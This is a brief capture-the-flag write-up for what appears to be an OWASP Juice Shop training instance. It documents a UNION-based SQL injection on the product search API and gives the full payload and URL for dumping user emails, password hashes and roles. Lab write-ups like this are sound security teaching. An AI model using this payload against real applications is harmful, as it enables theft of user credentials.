### Technique used
- SQL Injection
- Union SQL injection

### Tool used
- Web Browser
- Keyboard

### Attack Type
- Injection

### How to reproduce
- From the Database schema challenge, we know the Users table has the following columns:
  - id
  - username
  - email
  - password
  - role
  - deluxeToken
  - lastLoginIp
  - profileImage
  - totpSecret
  - isActive
  - createdAt
  - updatedAt
  - deletedAt
- Use the same method as the DB schema challenge
- Injection directly to the API (`/rest/products`): `')) UNION SELECT id, username, email, password, role, '6', '7', '8', '9' FROM Users--`
- Need to have the same amount of columns
- `')`closes the original query
- `UNION SELECT` combines results from Users table
- Url: `https://ctf.juice.cyber.epitest.eu/rest/products/search?q=')) UNION SELECT id, username, email, password, role, '6', '7', '8', '9' FROM Users--`

### Flag
- 